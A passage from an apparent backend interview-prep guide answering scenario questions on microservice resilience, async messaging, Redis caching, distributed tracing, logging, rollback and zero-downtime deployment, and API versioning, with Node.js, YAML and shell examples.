> **📖 Definition:** After a bad deployment, first restore service (rollback), then investigate with logs, health checks and config diffs.
>
> **🏢 Real-time Example:** A new release makes the site return 502. The team rolls back to the previous Docker image tag within minutes, then finds the new build was missing a required env variable.

**Answer:**

```
Immediate response:

1. ROLLBACK FIRST, investigate later
   - Revert to last known good version
   - Blue-Green: Switch traffic back to blue (old) environment
   - ECS/K8s: Roll back to previous task definition
   - EC2: Deploy previous version from artifact

2. Check what changed
   - Git diff between old and new version
   - New environment variables needed?
   - Database migrations run?
   - New dependencies installed?

3. Check application logs
   - CloudWatch Logs
   - PM2 logs
   - Docker logs

4. Common post-deployment issues:
   - New env vars not set in production
   - Database migration failed
   - Breaking API changes
   - Port conflicts
   - Health check failing (new endpoint not responding)
   - File permissions changed
   - Node.js version mismatch

5. Prevention strategies:
   - Blue-Green deployment (zero downtime)
   - Canary deployment (gradual rollout)
   - Health checks before switching traffic
   - Automated rollback on health check failure
   - Smoke tests after deployment

6. AWS-specific:
   - ALB health checks failing → target group shows unhealthy
   - CodeDeploy: Check deployment lifecycle hooks
   - ECS: Check task definition, container logs
```

---

<a id="scenario-10-microservices"></a>
## Scenario 10: Microservices

<a id="q46-one-microservice-is-down-how-will-other-services-behave"></a>
### Q46. One microservice is down. How will other services behave?

> **📖 Definition:** Resilience in microservices: one failing service must not take down others. Use timeouts, retries, circuit breakers, fallbacks and async messaging.
>
> **🏢 Real-time Example:** On Amazon, if the 'Recommendations' service is down, the product page still loads and just hides the recommendations section.

**Answer:**

```javascript
// Without resilience patterns: Cascading failure!
// User Service → Order Service (DOWN) → Payment Service
// All services fail because they wait for Order Service

// Solution: Implement resilience patterns

// 1. Circuit Breaker (stops calling failed service)
const CircuitBreaker = require('opossum');

const orderServiceBreaker = new CircuitBreaker(callOrderService, {
  timeout: 3000,
  errorThresholdPercentage: 50,
  resetTimeout: 30000
});

// When Order Service is down, return graceful degradation
orderServiceBreaker.fallback(() => ({
  orders: [],
  message: 'Order service temporarily unavailable'
}));

// 2. Retry with backoff
async function callWithRetry(serviceFn, retries = 3) {
  for (let i = 0; i < retries; i++) {
    try {
      return await serviceFn();
    } catch (error) {
      if (i === retries - 1) throw error;
      await sleep(Math.pow(2, i) * 1000); // 1s, 2s, 4s
    }
  }
}

// 3. Bulkhead pattern (isolate failures)
// Limit concurrent calls to each service
const Bottleneck = require('bottleneck');
const orderLimiter = new Bottleneck({ maxConcurrent: 10, minTime: 100 });

// 4. Graceful degradation
app.get('/api/dashboard', async (req, res) => {
  const results = await Promise.allSettled([
    getUserProfile(req.user.id),
    getRecentOrders(req.user.id),      // Might fail
    getRecommendations(req.user.id)    // Might fail
  ]);
  
  res.json({
    profile: results[0].status === 'fulfilled' ? results[0].value : null,
    orders: results[1].status === 'fulfilled' ? results[1].value : [],
    recommendations: results[2].status === 'fulfilled' ? results[2].value : [],
    warnings: results.filter(r => r.status === 'rejected').map(() => 'Some data unavailable')
  });
});

// 5. Health checks
// Each service checks dependencies on startup
async function healthCheck() {
  const checks = {
    database: await checkMongo(),
    redis: await checkRedis(),
    orderService: await pingService('http://order-service/health')
  };
  return checks;
}
```

---

<a id="q47-notification-service-is-slow-will-you-call-it-synchronously-or-asynchronously-why"></a>
### Q47. Notification service is slow. Will you call it synchronously or asynchronously? Why?

> **📖 Definition:** Use asynchronous communication (queue/event) for non-critical tasks like notifications, so the main request does not wait for them.
>
> **🏢 Real-time Example:** After a user places an order, the order API responds immediately and publishes an `order.created` event. A notification service consumes it later and sends the email/SMS, with retries if it fails.

**Answer:**

**Asynchronously!** Always.

```javascript
// BAD: Synchronous call (blocks user's request)
app.post('/api/orders', async (req, res) => {
  const order = await Order.create(req.body);
  
  // User waits while email sends (2-5 seconds!)
  await notificationService.sendEmail(order.userId, 'Order placed!');
  await notificationService.sendSMS(order.userId, 'Order confirmed');
  await notificationService.sendPush(order.userId, 'Your order is placed');
  
  res.json(order); // User waited 10+ seconds!
});

// GOOD: Asynchronous (fire and forget / message queue)
const Queue = require('bull');
const notificationQueue = new Queue('notifications', redisUrl);

app.post('/api/orders', async (req, res) => {
  const order = await Order.create(req.body);
  
  // Non-blocking: Add to queue and respond immediately
  await notificationQueue.add('orderPlaced', {
    userId: order.userId,
    orderId: order._id,
    type: 'order_confirmation'
  });
  
  res.status(201).json(order); // Instant response!
});

// Separate notification worker (can be different service)
notificationQueue.process('orderPlaced', async (job) => {
  const { userId, orderId } = job.data;
  
  // These run in background, don't affect user experience
  await sendEmail(userId, 'order_confirmation', { orderId });
  await sendSMS(userId, 'Your order is confirmed');
  await sendPushNotification(userId, 'Order placed!');
});

// WHY Async?
// 1. User gets instant response (better UX)
// 2. If notification fails, order still succeeds
// 3. Can retry failed notifications without affecting main flow
// 4. Can process notifications at own pace (no overwhelm)
// 5. Services are decoupled (can deploy independently)
```

---

<a id="q48-how-will-two-microservices-communicate-securely"></a>
### Q48. How will two microservices communicate securely?

> **📖 Definition:** Secure service-to-service communication uses mTLS, JWT/service tokens, private networks, API gateway and secrets management.
>
> **🏢 Real-time Example:** The Payment service accepts calls only from the Order service by validating a signed service JWT and running inside a private VPC subnet.

**Answer:**

```javascript
// 1. Internal API Key / Service Token
// Service A calls Service B with shared secret
const serviceClient = axios.create({
  baseURL: 'http://order-service:3001',
  headers: {
    'X-Service-Key': process.env.INTERNAL_SERVICE_KEY,
    'X-Service-Name': 'user-service'
  }
});

// Service B validates:
const validateServiceKey = (req, res, next) => {
  const key = req.headers['x-service-key'];
  if (key !== process.env.INTERNAL_SERVICE_KEY) {
    return res.status(403).json({ message: 'Invalid service key' });
  }
  next();
};

// 2. mTLS (Mutual TLS) - Both sides verify certificates
// Best for production microservices
// Service mesh (Istio, Linkerd) handles this automatically

// 3. JWT for service-to-service
// Each service has its own signing key
const serviceToken = jwt.sign(
  { service: 'user-service', permissions: ['read:orders'] },
  SERVICE_PRIVATE_KEY,
  { expiresIn: '5m', algorithm: 'RS256' }
);

// 4. Network-level security
// - Services in private subnet (no public access)
// - Security groups allow only specific service-to-service traffic
// - VPC peering for cross-VPC communication

// 5. AWS-specific: IAM roles + VPC
// Services in same VPC communicate via private IP
// Use AWS Service Discovery for DNS-based discovery

// 6. Message Queue (for async communication)
// RabbitMQ/SQS with access policies
// Only authorized services can publish/consume from specific queues
```

---

<a id="q49-how-will-you-trace-a-request-that-passes-through-multiple-microservices"></a>
### Q49. How will you trace a request that passes through multiple microservices?

> **📖 Definition:** Distributed tracing assigns a unique trace/correlation ID to a request and passes it through every service, so you can follow one request end to end.
>
> **🏢 Real-time Example:** A checkout takes 8s. In Jaeger or Zipkin you see the trace: Order (50ms) -> Inventory (100ms) -> Payment (7s). The Payment service is the bottleneck.

**Answer:**

```javascript
// Distributed Tracing - Track a single request across all services

// 1. Correlation ID (Simple approach)
const { v4: uuidv4 } = require('uuid');

// Gateway/First service: Generate trace ID
app.use((req, res, next) => {
  req.traceId = req.headers['x-trace-id'] || uuidv4();
  res.setHeader('x-trace-id', req.traceId);
  next();
});

// Pass trace ID to all downstream calls
async function callOrderService(data, traceId) {
  return axios.post('http://order-service/api/orders', data, {
    headers: { 'x-trace-id': traceId }
  });
}

// Log with trace ID everywhere
const logger = (req) => ({
  info: (msg, data) => console.log(JSON.stringify({
    traceId: req.traceId,
    service: 'user-service',
    timestamp: new Date().toISOString(),
    message: msg,
    ...data
  }))
});

// 2. OpenTelemetry (Industry standard)
const { NodeTracerProvider } = require('@opentelemetry/sdk-trace-node');
const { JaegerExporter } = require('@opentelemetry/exporter-jaeger');

const provider = new NodeTracerProvider();
provider.addSpanProcessor(new SimpleSpanProcessor(new JaegerExporter()));
provider.register();

const tracer = trace.getTracer('my-service');

app.get('/api/orders', async (req, res) => {
  const span = tracer.startSpan('get-orders');
  
  span.setAttribute('userId', req.user.id);
  const orders = await orderService.getOrders(req.user.id);
  
  span.end();
  res.json(orders);
});

// 3. Structured logging with trace context
// All services log with same traceId
// In ELK/CloudWatch, filter by traceId to see full request flow:
// [user-service] traceId=abc123 → Received GET /api/dashboard
// [user-service] traceId=abc123 → Calling order-service
// [order-service] traceId=abc123 → Received GET /api/orders?userId=1
// [order-service] traceId=abc123 → DB query: 25ms
// [order-service] traceId=abc123 → Response: 200 (30ms)
// [user-service] traceId=abc123 → Response: 200 (45ms)

// 4. Tools: Jaeger, Zipkin, AWS X-Ray, Datadog APM
```

---

<a id="scenario-11-caching"></a>
## Scenario 11: Caching

<a id="q50-product-api-receives-50000-requests-per-minute-how-will-you-reduce-database-load"></a>
### Q50. Product API receives 50,000 requests per minute. How will you reduce database load?

> **📖 Definition:** Caching stores frequently read data in fast memory (Redis) so the database is not hit on every request.
>
> **🏢 Real-time Example:** Product details rarely change. Caching `product:123` in Redis for 10 minutes serves 50,000 requests/min from memory and the DB only gets a few.

**Answer:**

```javascript
// Multi-layer caching strategy:

const Redis = require('ioredis');
const redis = new Redis(process.env.REDIS_URL);

// Layer 1: In-memory cache (fastest, per-instance)
const NodeCache = require('node-cache');
const localCache = new NodeCache({ stdTTL: 60, maxKeys: 1000 });

// Layer 2: Redis (shared across instances)
// Layer 3: Database (last resort)

app.get('/api/products', async (req, res) => {
  const cacheKey = `products:${req.query.category || 'all'}:page:${req.query.page || 1}`;
  
  // Check local cache first (sub-millisecond)
  const localData = localCache.get(cacheKey);
  if (localData) return res.json(localData);
  
  // Check Redis (1-2ms)
  const redisData = await redis.get(cacheKey);
  if (redisData) {
    const parsed = JSON.parse(redisData);
    localCache.set(cacheKey, parsed); // Populate local cache
    return res.json(parsed);
  }
  
  // Database query (50-500ms)
  const products = await Product.find(buildQuery(req.query))
    .sort({ createdAt: -1 })
    .skip((req.query.page - 1) * 20)
    .limit(20)
    .lean();
  
  const response = { data: products, page: req.query.page, total: products.length };
  
  // Store in both caches
  await redis.setEx(cacheKey, 300, JSON.stringify(response)); // 5 min in Redis
  localCache.set(cacheKey, response); // 1 min local
  
  res.json(response);
});

// For individual products (high cache hit rate)
app.get('/api/products/:id', async (req, res) => {
  const key = `product:${req.params.id}`;
  
  const cached = await redis.get(key);
  if (cached) return res.json(JSON.parse(cached));
  
  const product = await Product.findById(req.params.id).lean();
  if (!product) return res.status(404).json({ message: 'Not found' });
  
  await redis.setEx(key, 600, JSON.stringify(product)); // 10 min
  res.json(product);
});

// Cache-aside pattern with write-through
app.put('/api/products/:id', async (req, res) => {
  const product = await Product.findByIdAndUpdate(req.params.id, req.body, { new: true });
  
  // Invalidate cache on update
  await redis.del(`product:${req.params.id}`);
  // Also invalidate list caches
  const keys = await redis.keys('products:*');
  if (keys.length) await redis.del(keys);
  
  res.json(product);
});
```

---

<a id="q51-cached-data-becomes-outdated-how-will-you-refresh-or-invalidate-the-cache"></a>
### Q51. Cached data becomes outdated. How will you refresh or invalidate the cache?

> **📖 Definition:** Cache invalidation keeps cache consistent with the DB using TTL, write-through, or deleting the key when data changes.
>
> **🏢 Real-time Example:** When the admin changes a product price, the update API deletes `product:123` from Redis. The next read fetches the new price from DB and re-caches it.

**Answer:**

```javascript
// Strategy 1: TTL (Time-To-Live) - Simplest
await redis.setEx('product:123', 300, data); // Auto-expires in 5 min
// Pros: Simple, automatic
// Cons: Data can be stale for up to TTL duration

// Strategy 2: Cache Invalidation on Write (Event-driven)
// When data changes, delete cache immediately
async function updateProduct(id, data) {
  const product = await Product.findByIdAndUpdate(id, data, { new: true });
  
  // Invalidate related caches
  await redis.del(`product:${id}`);
  await redis.del('products:all:page:1'); // List cache
  
  // Publish event for other instances
  await redis.publish('cache:invalidate', JSON.stringify({ type: 'product', id }));
  
  return product;
}

// Subscribe to invalidation events (all instances)
const subscriber = new Redis(process.env.REDIS_URL);
subscriber.subscribe('cache:invalidate');
subscriber.on('message', (channel, message) => {
  const { type, id } = JSON.parse(message);
  localCache.del(`${type}:${id}`); // Clear local cache
});

// Strategy 3: Write-Through Cache
async function createOrder(data) {
  const order = await Order.create(data);
  await redis.setEx(`order:${order._id}`, 600, JSON.stringify(order)); // Update cache
  return order;
}

// Strategy 4: Cache Warming (Preload popular data)
async function warmCache() {
  const popularProducts = await Product.find().sort({ views: -1 }).limit(100).lean();
  const pipeline = redis.pipeline();
  
  popularProducts.forEach(product => {
    pipeline.setEx(`product:${product._id}`, 3600, JSON.stringify(product));
  });
  
  await pipeline.exec();
  console.log('Cache warmed with 100 popular products');
}

// Run on server start and periodically
warmCache();
setInterval(warmCache, 30 * 60 * 1000); // Every 30 minutes

// Strategy 5: Stale-While-Revalidate
async function getWithSWR(key, fetchFn, ttl = 300) {
  const cached = await redis.get(key);
  
  if (cached) {
    const { data, timestamp } = JSON.parse(cached);
    const age = (Date.now() - timestamp) / 1000;
    
    if (age > ttl * 0.8) {
      // Cache is getting stale - refresh in background
      fetchFn().then(freshData => {
        redis.setEx(key, ttl, JSON.stringify({ data: freshData, timestamp: Date.now() }));
      });
    }
    
    return data; // Return stale data immediately
  }
  
  // Cache miss - fetch fresh
  const data = await fetchFn();
  await redis.setEx(key, ttl, JSON.stringify({ data, timestamp: Date.now() }));
  return data;
}
```

---

<a id="q52-redis-goes-down-how-should-the-application-behave"></a>
### Q52. Redis goes down. How should the application behave?

> **📖 Definition:** Graceful degradation: the cache is an optimization, not a dependency. If Redis is down, fall back to the DB and log the failure.
>
> **🏢 Real-time Example:** During a Redis outage, the app queries MongoDB directly. Pages are slower but still work, and rate limiting on the DB prevents overload.

**Answer:**

```javascript
// The app MUST NOT crash if Redis is down!
// Graceful degradation: Fall back to database

class CacheService {
  constructor() {
    this.redis = new Redis(process.env.REDIS_URL, {
      retryDelayOnFailover: 1000,
      maxRetriesPerRequest: 1, // Don't wait too long
      enableOfflineQueue: false // Don't queue commands when disconnected
    });
    
    this.isAvailable = true;
    
    this.redis.on('error', (err) => {
      console.error('Redis error:', err.message);
      this.isAvailable = false;
    });
    
    this.redis.on('connect', () => {
      console.log('Redis connected');
      this.isAvailable = true;
    });
  }
  
  async get(key) {
    if (!this.isAvailable) return null; // Skip cache entirely
    
    try {
      const data = await this.redis.get(key);
      return data ? JSON.parse(data) : null;
    } catch (error) {
      console.warn('Cache get failed:', error.message);
      return null; // Graceful fallback
    }
  }
  
  async set(key, value, ttl = 300) {
    if (!this.isAvailable) return; // Skip silently
    
    try {
      await this.redis.setEx(key, ttl, JSON.stringify(value));
    } catch (error) {
      console.warn('Cache set failed:', error.message);
      // Don't throw - cache is optional
    }
  }
  
  async del(key) {
    if (!this.isAvailable) return;
    try {
      await this.redis.del(key);
    } catch (error) {
      console.warn('Cache del failed:', error.message);
    }
  }
}

const cache = new CacheService();

// Usage - works whether Redis is up or down
app.get('/api/products/:id', async (req, res) => {
  const cacheKey = `product:${req.params.id}`;
  
  // Try cache (returns null if Redis is down)
  const cached = await cache.get(cacheKey);
  if (cached) return res.json(cached);
  
  // Always have database as fallback
  const product = await Product.findById(req.params.id).lean();
  if (!product) return res.status(404).json({ message: 'Not found' });
  
  // Try to cache (silently fails if Redis is down)
  await cache.set(cacheKey, product, 600);
  
  res.json(product);
});

// Health check includes Redis status
app.get('/health', async (req, res) => {
  res.json({
    status: 'OK',
    cache: cache.isAvailable ? 'connected' : 'degraded',
    database: mongoose.connection.readyState === 1 ? 'connected' : 'disconnected'
  });
});
```

---

<a id="scenario-12-logging-monitoring"></a>
## Scenario 12: Logging & Monitoring

<a id="q53-production-issue-is-reported-but-no-one-can-reproduce-it-locally-how-will-you-investigate"></a>
### Q53. Production issue is reported but no one can reproduce it locally. How will you investigate?

> **📖 Definition:** When a bug cannot be reproduced, rely on observability: structured logs, request IDs, metrics, traces, and data/config differences.
>
> **🏢 Real-time Example:** A customer says 'payment failed' only on Tuesdays. Using the request ID in logs, you find a nightly job locks the orders table during that time, causing timeouts.

**Answer:**

```javascript
// 1. Check production logs (structured logging is key!)
// Use Winston/Pino with structured JSON logs

const winston = require('winston');
const logger = winston.createLogger({
  format: winston.format.combine(
    winston.format.timestamp(),
    winston.format.json()
  ),
  transports: [
    new winston.transports.File({ filename: 'error.log', level: 'error' }),
    new winston.transports.File({ filename: 'combined.log' })
  ]
});

// Log with context
app.use((req, res, next) => {
  req.requestId = require('crypto').randomUUID();
  
  res.on('finish', () => {
    logger.info('Request completed', {
      requestId: req.requestId,
      method: req.method,
      url: req.originalUrl,
      statusCode: res.statusCode,
      duration: Date.now() - req.startTime,
      userId: req.user?.id,
      userAgent: req.headers['user-agent'],
      ip: req.ip
    });
  });
  
  req.startTime = Date.now();
  next();
});

// 2. Check error tracking (Sentry/Bugsnag)
const Sentry = require('@sentry/node');
Sentry.init({ dsn: process.env.SENTRY_DSN, environment: 'production' });
// Sentry captures: stack trace, browser info, user context, breadcrumbs

// 3. Compare environments
// Check: Node version, npm packages, OS, env vars, data differences
// Production might have data your local DB doesn't have

// 4. Enable detailed logging temporarily
// Add debug logs around the suspected area
if (process.env.DEBUG_MODE === 'true') {
  logger.debug('Detailed state', { variableA, variableB, requestBody: req.body });
}

// 5. Check metrics
// - Response times (P95, P99)
// - Error rates
// - Memory/CPU usage
// - Database connection pool status

// 6. Try to reproduce with production data (sanitized)
// Export problematic user's data to local, test with same inputs

// 7. Feature flags to toggle behavior
// if (featureFlag.isEnabled('new-calculation')) { ... }
```

---

<a id="q54-users-report-intermittent-failures-which-logs-and-metrics-will-you-check"></a>
### Q54. Users report intermittent failures. Which logs and metrics will you check?

> **📖 Definition:** Intermittent failures show up as patterns in error rate, latency percentiles (p95/p99), resource usage, DB connections and deployments.
>
> **🏢 Real-time Example:** 5% of requests fail randomly. Metrics show the DB connection pool is exhausted at peak, so some requests time out waiting for a connection.

**Answer:**

```javascript
// Intermittent = happens sometimes, not always. Hardest to debug!

// 1. Correlation: WHEN do failures happen?
// Check time-based patterns:
// - Every hour? (Cron job conflict)
// - During peak hours? (Resource exhaustion)
// - After deployment? (New bug)

// 2. Metrics to check:
const metrics = {
  // Application metrics
  requestRate: 'requests per second',
  errorRate: 'errors / total requests (should be < 1%)',
  p95Latency: '95th percentile response time',
  activeConnections: 'concurrent connections',
  
  // Infrastructure metrics
  cpuUsage: 'should be < 70%',
  memoryUsage: 'should be < 80%',
  diskIO: 'read/write operations per second',
  networkIO: 'bandwidth usage',
  
  // Database metrics
  connectionPoolUsage: 'available vs used connections',
  queryTime: 'average query execution time',
  lockWaitTime: 'time spent waiting for locks',
  
  // External dependencies
  thirdPartyResponseTime: 'external API latency',
  thirdPartyErrorRate: 'external API failures'
};

// 3. Logs to check:
// - Error logs with stack traces
// - Timeout logs
// - Connection refused logs
// - "Resource exhausted" messages

// 4. Common causes of intermittent failures:
// - Connection pool exhausted (all DB connections in use)
// - Memory spikes causing GC pauses
// - DNS resolution timeouts
// - Race conditions under load
// - Third-party API rate limiting
// - SSL certificate renewal
// - Database failover

// 5. Add health check with dependency status
app.get('/health/detailed', async (req, res) => {
  const checks = {
    mongodb: await checkMongo(),
    redis: await checkRedis(),
    externalAPI: await checkExternalAPI(),
    memory: process.memoryUsage(),
    uptime: process.uptime(),
    dbPoolSize: mongoose.connection.client.topology?.s?.pool?.totalConnectionCount
  };
  
  const allHealthy = Object.values(checks).every(c => c.status !== 'unhealthy');
  res.status(allHealthy ? 200 : 503).json(checks);
});
```

---

<a id="q55-how-would-you-correlate-logs-across-multiple-services"></a>
### Q55. How would you correlate logs across multiple services?

> **📖 Definition:** Log correlation means attaching the same correlation ID to all logs from a request across services so you can search them together.
>
> **🏢 Real-time Example:** A gateway generates `x-request-id: abc123` and each service logs it. Searching `abc123` in Kibana/CloudWatch shows the whole journey of one order.

**Answer:**

```javascript
// Use a Correlation ID (Trace ID) that flows through all services

// 1. Generate at entry point (API Gateway or first service)
// middleware/correlation.js
const correlationMiddleware = (req, res, next) => {
  // Use existing trace ID or generate new one
  req.correlationId = req.headers['x-correlation-id'] || 
                      req.headers['x-request-id'] || 
                      crypto.randomUUID();
  
  // Set in response headers for debugging
  res.setHeader('x-correlation-id', req.correlationId);
  next();
};

// 2. Include in all log entries
const createLogger = (serviceName) => {
  return {
    info: (message, data = {}, req = null) => {
      console.log(JSON.stringify({
        level: 'info',
        service: serviceName,
        correlationId: req?.correlationId || 'no-context',
        timestamp: new Date().toISOString(),
        message,
        ...data
      }));
    },
    error: (message, error, req = null) => {
      console.error(JSON.stringify({
        level: 'error',
        service: serviceName,
        correlationId: req?.correlationId || 'no-context',
        timestamp: new Date().toISOString(),
        message,
        error: { message: error.message, stack: error.stack }
      }));
    }
  };
};

const logger = createLogger('order-service');

// 3. Pass to downstream services
async function callPaymentService(orderData, correlationId) {
  return axios.post('http://payment-service/api/charge', orderData, {
    headers: { 'x-correlation-id': correlationId }
  });
}

// 4. Centralized log aggregation (ELK Stack or CloudWatch)
// All services push logs to same place
// Search by correlationId to see entire request flow:

// [2024-03-15T10:00:00] api-gateway  | correlationId=abc123 | Received POST /api/orders
// [2024-03-15T10:00:01] order-service | correlationId=abc123 | Creating order for user_456
// [2024-03-15T10:00:02] order-service | correlationId=abc123 | Calling payment service
// [2024-03-15T10:00:03] payment-svc  | correlationId=abc123 | Processing payment $99.99
// [2024-03-15T10:00:04] payment-svc  | correlationId=abc123 | Payment successful
// [2024-03-15T10:00:04] order-service | correlationId=abc123 | Order created successfully
// [2024-03-15T10:00:05] notif-svc    | correlationId=abc123 | Sending confirmation email

// 5. Tools: ELK (Elasticsearch + Logstash + Kibana), AWS CloudWatch Insights, Datadog, Splunk
```

---

<a id="scenario-13-deployment-cicd"></a>
## Scenario 13: Deployment & CI/CD

<a id="q56-deployment-failed-in-production-what-is-your-rollback-strategy"></a>
### Q56. Deployment failed in production. What is your rollback strategy?

> **📖 Definition:** Rollback strategy: redeploy the previous known-good version quickly (versioned images, blue-green or canary), and handle DB migrations backward compatibly.
>
> **🏢 Real-time Example:** Release v2.3 breaks login. With Kubernetes you run `kubectl rollout undo deployment/api` and traffic is back on v2.2 in about a minute.

**Answer:**

```yaml
# Strategy 1: Blue-Green Deployment
# Two identical environments (blue = current, green = new)
# Switch traffic instantly if something goes wrong

# AWS ALB Target Groups:
# Blue (current): target-group-blue → EC2 instances running v1.0
# Green (new):    target-group-green → EC2 instances running v1.1

# Rollback: Switch ALB back to blue target group (< 1 minute)
```

```bash
# Strategy 2: Container-based rollback (Docker/ECS)
# Keep previous image tags
docker tag myapp:latest myapp:v1.0-backup
docker push myapp:v1.1  # New version

# Rollback:
docker pull myapp:v1.0-backup
docker-compose up -d

# ECS: Update task definition to previous revision
aws ecs update-service --cluster prod --service myapp --task-definition myapp:42
# (where 42 is the previous working revision)
```

```javascript
// Strategy 3: Git-based rollback
// Revert the commit and redeploy
// git revert HEAD
// git push origin main
// CI/CD auto-deploys the reverted code

// Strategy 4: Feature flags (safest)
// Deploy code but keep feature disabled
// If issues: turn off flag, no redeployment needed
const LaunchDarkly = require('launchdarkly-node-server-sdk');

app.get('/api/products', async (req, res) => {
  const useNewAlgorithm = await ldClient.variation('new-search-algo', user, false);
  
  if (useNewAlgorithm) {
    return res.json(await newSearch(req.query));
  }
  return res.json(await oldSearch(req.query)); // Safe fallback
});
```

```yaml
# Strategy 5: Kubernetes rollback
# kubectl rollout undo deployment/myapp
# kubectl rollout status deployment/myapp

# Deployment with rollback built-in:
apiVersion: apps/v1
kind: Deployment
spec:
  replicas: 3
  strategy:
    type: RollingUpdate
    rollingUpdate:
      maxSurge: 1
      maxUnavailable: 0  # Zero downtime
  revisionHistoryLimit: 10  # Keep 10 previous versions
```

---

<a id="q57-tests-pass-locally-but-fail-in-the-ci-pipeline-what-could-be-the-reasons"></a>
### Q57. Tests pass locally but fail in the CI pipeline. What could be the reasons?

> **📖 Definition:** CI environments are clean and differ from local: different Node version, missing env vars, test order, timing, unavailable services or case-sensitive file systems.
>
> **🏢 Real-time Example:** Tests pass on Windows but fail on Linux CI because an import uses `./User.js` while the file is `user.js`. Linux is case-sensitive.

**Answer:**

```
Common causes:

1. Environment differences:
   - Node.js version mismatch (local: v18, CI: v16)
   - OS differences (local: Windows/Mac, CI: Linux)
   - Different npm/yarn versions
   
   Fix: Use .nvmrc or engines field in package.json
   { "engines": { "node": ">=18.0.0" } }

2. Missing environment variables:
   - .env file exists locally but not in CI
   - Fix: Configure CI secrets/variables

3. Database/Service dependencies:
   - Local has MongoDB running, CI doesn't
   - Fix: Use Docker in CI or mock external services
   
4. Timezone issues:
   - Local: IST (UTC+5:30), CI: UTC
   - Tests with date comparisons fail
   
5. File system differences:
   - Case sensitivity: 'User.js' vs 'user.js' (Mac is case-insensitive, Linux isn't)
   - Path separators: \ vs /
   
6. Race conditions:
   - Tests pass with fast local SSD but fail with slower CI disk
   - Async tests without proper await
   
7. Stale dependencies:
   - Local node_modules has old cached versions
   - CI does fresh install

8. Order-dependent tests:
   - Tests pass when run together locally but fail in isolation
   - Fix: Each test should be independent

9. Network access:
   - CI might not have access to external APIs
   - Fix: Mock external calls in tests
```

```yaml
# Fix: Ensure CI mirrors local setup
# .github/workflows/test.yml
name: Test
on: push
jobs:
  test:
    runs-on: ubuntu-latest
    services:
      mongodb:
        image: mongo:6
        ports: ['27017:27017']
      redis:
        image: redis:7
        ports: ['6379:6379']
    steps:
      - uses: actions/checkout@v3
      - uses: actions/setup-node@v3
        with:
          node-version: '18'
          cache: 'npm'
      - run: npm ci
      - run: npm test
        env:
          MONGO_URI: mongodb://localhost:27017/test
          REDIS_URL: redis://localhost:6379
          NODE_ENV: test
```

---

<a id="q58-how-do-you-ensure-zero-or-minimal-downtime-during-deployment"></a>
### Q58. How do you ensure zero or minimal downtime during deployment?

> **📖 Definition:** Zero-downtime deployment keeps the old version serving until the new one is healthy: rolling update, blue-green, canary, health checks and graceful shutdown.
>
> **🏢 Real-time Example:** In Kubernetes rolling updates, new pods start and pass readiness checks before old pods are terminated, so users never see downtime.

**Answer:**

```javascript
// 1. Rolling Deployment (ECS/Kubernetes)
// Replace instances one at a time
// At least N instances always running

// ECS Service configuration:
// minimumHealthyPercent: 50 (at least half running)
// maximumPercent: 200 (can have double during deployment)

// 2. Graceful Shutdown (important!)
const server = app.listen(5000);

process.on('SIGTERM', () => {
  console.log('SIGTERM received. Shutting down gracefully...');
  
  server.close(() => {
    // Close DB connections
    mongoose.connection.close(false, () => {
      console.log('All connections closed. Exiting.');
      process.exit(0);
    });
  });
  
  // Force exit if graceful shutdown takes too long
  setTimeout(() => {
    console.error('Forced shutdown after timeout');
    process.exit(1);
  }, 30000);
});

// 3. Health Checks (ALB waits for healthy before sending traffic)
app.get('/health', (req, res) => {
  if (isShuttingDown) return res.status(503).json({ status: 'shutting-down' });
  res.json({ status: 'healthy' });
});

// 4. Database Migrations (non-breaking)
// BAD: Rename column in same deployment (breaks old code)
// GOOD: 
// Deploy 1: Add new column
// Deploy 2: Migrate data, use new column
// Deploy 3: Remove old column

// 5. Blue-Green with ALB
// Both versions run simultaneously
// Switch traffic at load balancer level

// 6. Canary Deployment
// Route 5% traffic to new version
// Monitor errors for 10 minutes
// If OK, increase to 25%, 50%, 100%
// If errors, route all traffic back to old version
```

---

<a id="scenario-14-api-design"></a>
## Scenario 14: API Design

<a id="q59-you-need-to-introduce-a-breaking-api-change-how-will-you-avoid-affecting-existing-clients"></a>
### Q59. You need to introduce a breaking API change. How will you avoid affecting existing clients?

> **📖 Definition:** API versioning lets you release breaking changes without breaking existing clients, e.g. `/api/v1` and `/api/v2`, with a deprecation period.
>
> **🏢 Real-time Example:** Mobile app users on old versions still call `/v1/users`. You release `/v2/users` with a new response shape and keep v1 alive for 6 months.

**Answer:**

```javascript
// API Versioning - Never break existing clients!

// Strategy 1: URL versioning (most common)
app.use('/api/v1/products', v1ProductRoutes);
app.use('/api/v2/products', v2ProductRoutes);

// v1 returns: { id, name, price }
// v2 returns: { id, name, price, variants: [...], metadata: {...} }

// Strategy 2: Header-based versioning
app.use('/api/products', (req, res, next) => {
  const version = req.headers['api-version'] || '1';
  req.apiVersion = parseInt(version);
  next();
});

app.get('/api/products', (req, res) => {
  if (req.apiVersion >= 2) {
    return res.json(newFormat(products));
  }
  return res.json(legacyFormat(products)); // Old format still works
});

// Strategy 3: Deprecation workflow
// 1. Announce deprecation (response header)
app.use('/api/v1', (req, res, next) => {
  res.setHeader('Deprecation', 'true');
  res.setHeader('Sunset', 'Sat, 01 Jun 2025 00:00:00 GMT');
  res.setHeader('Link', '</api/v2>; rel="successor-version"');
  next();
});

// 2. Add new fields (non-breaking - safe to add anytime)
// Old: { name: "iPhone", price: 999 }
// New: { name: "iPhone", price: 999, currency: "USD", category: "phones" }
// Adding fields is NOT a breaking change!

// 3. Breaking changes (require new version):
// - Removing a field
// - Renaming a field
// - Changing field type (string → object)
// - Changing response structure
// - Changing authentication mechanism

// Migration period:
// - Keep v1 running for 6-12 months
// - Log v1 usage to track remaining clients
// - Send deprecation notices to API consumers
// - Eventually sunset v1
```

---

<a id="q60-two-different-teams-consume-your-api-how-will-you-maintain-backward-compatibility"></a>
### Q60. Two different teams consume your API. How will you maintain backward compatibility?

> **📖 Definition:** Backward compatibility means existing consumers keep working: only add optional fields, do not remove/rename, use versioning and contract tests.
>
> **🏢 Real-time Example:** Team A uses `name` in your response. Instead of renaming it to `fullName`, you add `fullName` and keep `name` until Team A migrates.

**Answer:**

```javascript
// 1. Additive-only changes (safe for all clients)
// You can ALWAYS safely:
// - Add new endpoints
// - Add new optional fields to responses
// - Add new optional query parameters
// - Add new optional request body fields

// 2. Response envelope pattern (flexible structure)
app.get('/api/products', async (req, res) => {
  const products = await Product.find().lean();
  
  res.json({
    success: true,
    data: products,
    meta: {
      total: products.length,
      page: 1,
      apiVersion: '2.1'
    }
  });
});

// 3. API Documentation (OpenAPI/Swagger)
// Share spec with consuming teams
// They can generate clients from spec
/**
 * @openapi
 * /api/products:
 *   get:
